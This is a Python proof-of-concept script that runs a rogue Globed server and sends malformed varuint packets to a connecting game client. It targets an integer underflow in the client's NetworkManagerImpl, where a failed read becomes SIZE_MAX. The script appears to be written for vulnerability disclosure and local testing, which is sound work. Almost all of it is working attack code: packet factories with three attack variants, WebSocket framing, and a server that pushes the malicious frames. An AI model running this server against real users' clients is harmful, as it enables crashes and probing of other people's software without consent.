#!/usr/bin/env python3
"""
PoC: Globed unpackedSize integer underflow — rogue server trigger
=================================================================
Vulnerability:
  src/core/net/NetworkManagerImpl.cpp  lines 517 and 556

  size_t unpackedSize = breader.readVarUint().unwrapOr(-1);

  A malformed leading varuint causes readVarUint() to return Err,
  making unwrapOr(-1) coerce -1 → SIZE_MAX (0xFFFFFFFFFFFFFFFF).

  Currently unpackedSize is unused after assignment, but it is:
    - a latent OOM/crash if any decompression path is added
    - a logic gap that feeds raw garbage bytes to the capnp reader

This script acts as a minimal rogue Globed central server.
When a game client connects, it immediately sends one of the
malformed packets before the TLS/auth handshake can complete,
triggering the vulnerable receive path.

Usage (LAN / local testing only):
  1. python3 rogue_server.py
  2. In-game, point the Globed server URL to ws://127.0.0.1:4202
  3. Watch the Geode log — look for capnp parse errors or silence
     where a crash would be expected with a decompressor in place.

Note: Globed uses qunet (WebSocket / QUIC transport). This PoC
      targets the WebSocket path (central server = WS over TCP).
      The game server path (QUIC/UDP, line 556) is structurally
      identical and requires the same fix.

Ethical use only. Run against your own local client.
"""

import asyncio
import struct
import sys

# ── LEB128 varuint helpers ────────────────────────────────────────────────────

def encode_varuint(n: int) -> bytes:
    """Encode a non-negative integer as LEB128 (matches dbuf::writeVarUint)."""
    buf = []
    while True:
        byte = n & 0x7F
        n >>= 7
        if n:
            buf.append(byte | 0x80)
        else:
            buf.append(byte)
            break
    return bytes(buf)


# ── Malicious packet factories ────────────────────────────────────────────────

def packet_normal() -> bytes:
    """Well-formed packet: varuint(64) + minimal capnp placeholder."""
    header = encode_varuint(64)
    # 8 zero bytes — enough to satisfy capnp's segment-count read
    # without being a valid message (capnp will log an error, not crash)
    body   = b'\x00' * 8
    return header + body


def packet_attack_a_all_continuation() -> bytes:
    """
    Attack A — varuint with all continuation bits set (never terminates).
    readVarUint() → Err("truncated") → unwrapOr(-1) → SIZE_MAX.
    Remaining bytes after the overlong header are fed to capnp.
    """
    bad_header = bytes([0xFF] * 10)     # 10 continuation bytes, no terminator
    body       = bytes([0x00] * 8)      # ensure remBytes != 0
    return bad_header + body


def packet_attack_b_overlong() -> bytes:
    """
    Attack B — varuint spanning > 64 bits before a terminator byte.
    This triggers the overflow guard in most LEB128 implementations
    (shift >= 64), returning Err → unwrapOr(-1) → SIZE_MAX.
    """
    bad_header = bytes([0x80] * 9) + bytes([0x02])  # 70-bit value, terminates
    body       = bytes([0x00] * 8)
    return bad_header + body


def packet_attack_c_zero_body() -> bytes:
    """
    Attack C — a valid varuint but zero body bytes follow.
    remBytes == 0 → safely dropped by the existing guard.
    Included to confirm the guard fires correctly.
    """
    return encode_varuint(0)            # varuint(0), nothing after it


# ── WebSocket framing (RFC 6455, unmasked server→client frames) ──────────────

def ws_frame(payload: bytes) -> bytes:
    """Wrap payload in a minimal binary WebSocket frame (server→client)."""
    fin_opcode = 0x82           # FIN=1, opcode=2 (binary)
    length     = len(payload)

    if length < 126:
        header = struct.pack('BB', fin_opcode, length)
    elif length < 65536:
        header = struct.pack('!BBH', fin_opcode, 126, length)
    else:
        header = struct.pack('!BBQ', fin_opcode, 127, length)

    return header + payload


# ── HTTP → WebSocket upgrade response ────────────────────────────────────────

WS_UPGRADE = (
    b"HTTP/1.1 101 Switching Protocols\r\n"
    b"Upgrade: websocket\r\n"
    b"Connection: Upgrade\r\n"
    b"Sec-WebSocket-Accept: dGhlIHNhbXBsZSBub25jZQ==\r\n"  # placeholder
    b"\r\n"
)


# ── Server ────────────────────────────────────────────────────────────────────

ATTACKS = {
    'a': ('Attack A — all-continuation varuint → SIZE_MAX', packet_attack_a_all_continuation),
    'b': ('Attack B — overlong varuint (>64 bit) → SIZE_MAX', packet_attack_b_overlong),
    'c': ('Attack C — zero body, expect safe drop',           packet_attack_c_zero_body),
    'n': ('Baseline — normal well-formed packet',             packet_normal),
}


async def handle_client(reader: asyncio.StreamReader,
                         writer: asyncio.StreamWriter,
                         attack_key: str) -> None:
    peer = writer.get_extra_info('peername')
    print(f"[+] Connection from {peer}")

    # Consume the HTTP upgrade request (we don't validate it)
    try:
        await asyncio.wait_for(reader.readuntil(b'\r\n\r\n'), timeout=5.0)
    except asyncio.TimeoutError:
        print("[-] Timeout waiting for WS upgrade request")
        writer.close()
        return

    # Send upgrade response to complete the WebSocket handshake
    writer.write(WS_UPGRADE)
    await writer.drain()
    print(f"[+] WebSocket handshake complete")

    # Immediately send the malicious packet
    label, factory = ATTACKS[attack_key]
    payload = factory()
    frame   = ws_frame(payload)

    print(f"[*] Sending: {label}")
    print(f"    Raw payload ({len(payload)} bytes): {payload.hex()}")
    print(f"    WS frame   ({len(frame)} bytes):   {frame[:20].hex()}...")

    writer.write(frame)
    await writer.drain()

    # Keep connection open briefly so the client processes the frame
    await asyncio.sleep(2)
    writer.close()
    print(f"[-] Connection closed\n")


async def main(host: str = '127.0.0.1', port: int = 4202, attack: str = 'a') -> None:
    label, _ = ATTACKS[attack]
    print("═══════════════════════════════════════════════════════")
    print("Globed unpackedSize underflow — rogue server PoC")
    print("═══════════════════════════════════════════════════════")
    print(f"Mode   : {label}")
    print(f"Listen : ws://{host}:{port}")
    print(f"Target : set Globed server URL to ws://{host}:{port}")
    print("═══════════════════════════════════════════════════════\n")

    server = await asyncio.start_server(
        lambda r, w: handle_client(r, w, attack),
        host, port
    )

    async with server:
        await server.serve_forever()


if __name__ == '__main__':
    attack_key = sys.argv[1] if len(sys.argv) > 1 else 'a'
    if attack_key not in ATTACKS:
        print(f"Usage: python3 rogue_server.py [{'|'.join(ATTACKS)}]")
        sys.exit(1)
    asyncio.run(main(attack=attack_key))
